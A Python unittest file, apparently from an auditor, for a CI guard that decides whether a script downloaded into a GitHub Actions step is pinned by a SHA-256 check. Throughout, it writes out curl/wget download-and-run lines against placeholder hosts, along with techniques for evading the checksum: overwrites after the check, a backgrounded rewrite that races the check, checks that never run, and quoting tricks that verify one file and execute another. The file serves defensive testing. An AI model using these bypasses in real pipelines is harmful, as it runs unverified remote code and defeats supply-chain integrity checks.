"""Auditor tests for lane CORE-JUDGE (by the campaign auditor; builders never edit this file).

Spec: docs/campaigns/pec-hardening-2026-12/lanes/CORE-JUDGE.md, section 2. A script outside
the revision is a pinned tool only when the same script, before running it, (1) turned errexit
on, (2) checked that exact path against a literal SHA-256, and (3) did not name the path again
in between other than chmod or the run itself, "a rewrite, copy, append, redirect or second
download drops the pin". The claim it rests on: "the bytes that can run are fixed by a digest
in the revision, and a different file stops the step before it runs". Each refused case below
runs bytes the check never verified; every other path outside the revision stays
UNKNOWN_SCRIPT "exactly as before".
"""

from __future__ import annotations

import sys
import tempfile
import unittest
from pathlib import Path

ROOT = Path(__file__).resolve().parents[2]
sys.path.insert(0, str(ROOT / "tools"))

import pr_expense_guard as guard  # noqa: E402

ESCAPE = "UNKNOWN_SCRIPT script escapes the revision"
DIGEST = "72fa3e45ac20f3c3a512d6747b4fcf719e21f890e8c43e78d48a41fdfb900c4e"
SOURCE = "https://example.invalid/tool.bash"
OTHER = "https://example.invalid/other.bash"
TOOL = "/tmp/t.bash"
FETCH = f"curl -sSf -o {TOOL} {SOURCE}"
PIN = f"echo '{DIGEST}  {TOOL}' | sha256sum -c"
RUN = f"bash {TOOL}"


def _step(run: str) -> str:
    lines = ["name: lint", "on:", "  pull_request:", "jobs:", "  lint:", "    steps:"]
    lines += ["      - name: step", "        run: |"]
    lines += ["          " + line for line in run.splitlines()]
    return "\n".join(lines) + "\n"


class _Judge(unittest.TestCase):
    def verdict(self, *lines: str) -> list[str]:
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            for relative, text in (
                ("tests/unit/test_a.py", "def test_ok():\n    assert True\n"),
                (
                    ".github/workflows/ci.yml",
                    "name: CI\non:\n  pull_request:\njobs:\n  fast:\n    steps:\n"
                    "      - run: pytest tests/unit/test_a.py\n",
                ),
                (".github/workflows/lint.yml", _step("\n".join(lines) + "\n")),
            ):
                path = root / relative
                path.parent.mkdir(parents=True, exist_ok=True)
                path.write_text(text, encoding="utf-8")
            decision = guard.judge(
                root,
                event="pull_request",
                scope_resolved=True,
                changed_files=("README.md",),
            )
            return [
                finding for finding in decision.findings if finding.startswith(ESCAPE)
            ]

    def assert_refused(self, *lines: str, token: str = TOOL) -> None:
        self.assertIn(f"{ESCAPE} {token}", self.verdict(*lines), "\n".join(lines))


class PinnedToolStillClassifies(_Judge):
    """The other direction: the shape the lane exists for stays decided."""

    def test_fetch_check_chmod_run_under_errexit(self) -> None:
        self.assertEqual(
            [], self.verdict("set -euo pipefail", FETCH, PIN, f"chmod +x {TOOL}", RUN)
        )


class NamingThePathInAnotherSpellingDropsThePin(_Judge):
    """Section 2 item 3: a rewrite or redirect of the path drops the pin, however it is spelled."""

    def test_glued_long_output_option(self) -> None:
        self.assert_refused(
            "set -e", FETCH, PIN, f"curl -sSf --output={TOOL} {OTHER}", RUN
        )

    def test_glued_short_output_option(self) -> None:
        self.assert_refused("set -e", FETCH, PIN, f"wget -qO{TOOL} {OTHER}", RUN)

    def test_dd_output_operand(self) -> None:
        self.assert_refused("set -e", FETCH, PIN, f"dd if=/tmp/other of={TOOL}", RUN)

    def test_combined_stdout_stderr_redirect(self) -> None:
        self.assert_refused("set -e", FETCH, PIN, f"curl -sSf {OTHER} &>{TOOL}", RUN)


class WritingThePathWithoutItsLiteralNameDropsThePin(_Judge):
    """A copy, extraction or download that lands on the checked path is still a rewrite."""

    def test_copy_into_its_directory(self) -> None:
        self.assert_refused("set -e", FETCH, PIN, "cp /tmp/other/t.bash /tmp/", RUN)

    def test_copy_over_its_parent_directory(self) -> None:
        self.assert_refused(
            "set -e",
            f"curl -sSf -o /tmp/d/t.bash {SOURCE}",
            f"echo '{DIGEST}  /tmp/d/t.bash' | sha256sum -c",
            "cp -rT /tmp/other /tmp/d",
            "bash /tmp/d/t.bash",
            token="/tmp/d/t.bash",
        )

    def test_archive_extracted_into_its_directory(self) -> None:
        self.assert_refused("set -e", FETCH, PIN, "tar -xf /tmp/other.tar -C /tmp", RUN)

    def test_relative_write_after_changing_directory(self) -> None:
        self.assert_refused(
            "set -e", FETCH, PIN, "cd /tmp", f"curl -sSf -o t.bash {OTHER}", "cd -", RUN
        )

    def test_glob_that_matches_it(self) -> None:
        self.assert_refused(
            "set -e", FETCH, PIN, f"curl -sSf {OTHER} > /tmp/t.ba?", RUN
        )

    def test_rewrite_started_before_the_check(self) -> None:
        self.assert_refused(
            "set -e", FETCH, f"(sleep 2; curl -sSf -o {TOOL} {OTHER}) &", PIN, RUN
        )


class ACheckThatDoesNotRunPinsNothing(_Judge):
    """Section 2 item 2: the script checked the path before running it."""

    def test_check_in_a_branch_that_is_not_taken(self) -> None:
        self.assert_refused("set -e", FETCH, "if false; then", PIN, "fi", RUN)

    def test_check_in_a_function_that_is_never_called(self) -> None:
        self.assert_refused("set -e", FETCH, "verify() {", PIN, "}", RUN)


class ErrexitInAnotherShellIsNotErrexit(_Judge):
    """Section 2 item 1: the same script turned errexit on."""

    def test_errexit_set_in_a_subshell(self) -> None:
        self.assert_refused("( set -e )", FETCH, PIN, RUN)


class TheCheckedFileIsTheRunFile(unittest.TestCase):
    """Section 2: the bytes the run reads are the bytes the check read.

    Each case below was run in bash: the check prints OK and the run executes the
    other file.
    """

    def escapes(self, files: dict[str, str]) -> list[str]:
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            tree = {
                "tests/unit/test_a.py": "def test_ok():\n    assert True\n",
                ".github/workflows/ci.yml": (
                    "name: CI\non:\n  pull_request:\njobs:\n  fast:\n    steps:\n"
                    "      - run: pytest tests/unit/test_a.py\n"
                ),
                **files,
            }
            for relative, text in tree.items():
                path = root / relative
                path.parent.mkdir(parents=True, exist_ok=True)
                path.write_text(text, encoding="utf-8")
            decision = guard.judge(
                root,
                event="pull_request",
                scope_resolved=True,
                changed_files=("README.md",),
            )
            return [item for item in decision.findings if item.startswith(ESCAPE)]

    @staticmethod
    def steps(*runs: str) -> str:
        lines = [
            "name: lint",
            "on:",
            "  pull_request:",
            "jobs:",
            "  lint:",
            "    steps:",
        ]
        for index, run in enumerate(runs):
            lines += [f"      - name: step {index}", "        run: |"]
            lines += ["          " + line for line in run.splitlines()]
        return "\n".join(lines) + "\n"

    def test_a_tilde_path_is_checked_literally_and_run_from_home(self) -> None:
        # The quoted check reads ./~/t.bash; the unquoted run reads $HOME/t.bash.
        run = "\n".join(
            (
                "set -e",
                "mkdir -p '~'",
                f"curl -sSf -o '~/t.bash' {SOURCE}",
                f"curl -sSf -o ~/t.bash {OTHER}",
                f"echo '{DIGEST}  ~/t.bash' | sha256sum -c",
                "bash ~/t.bash",
            )
        )
        lint = self.steps(run)
        self.assertTrue(self.escapes({".github/workflows/lint.yml": lint}), run)

    def test_a_backslash_path_is_checked_literally_and_run_unescaped(self) -> None:
        # The quoted check reads /tmp/a\b; the unquoted run reads /tmp/ab.
        run = "\n".join(
            (
                "set -e",
                f"curl -sSf -o '/tmp/a\\b' {SOURCE}",
                f"curl -sSf -o /tmp/ab {OTHER}",
                f"echo '{DIGEST}  /tmp/a\\b' | sha256sum -c",
                "bash /tmp/a\\b",
            )
        )
        lint = self.steps(run)
        self.assertTrue(self.escapes({".github/workflows/lint.yml": lint}), run)

    def test_an_earlier_step_that_runs_a_backgrounding_script_ends_pinning(
        self,
    ) -> None:
        # The CTO-approved job rule refuses background steps; a repository script
        # run by an earlier step can start one just the same.
        files = {
            "tools/start.sh": f"(sleep 5; curl -sSf -o {TOOL} {OTHER}) &\n",
            ".github/workflows/lint.yml": self.steps(
                "bash tools/start.sh",
                "\n".join(("set -e", FETCH, PIN, RUN)),
            ),
        }
        self.assertTrue(self.escapes(files))


if __name__ == "__main__":
    unittest.main()
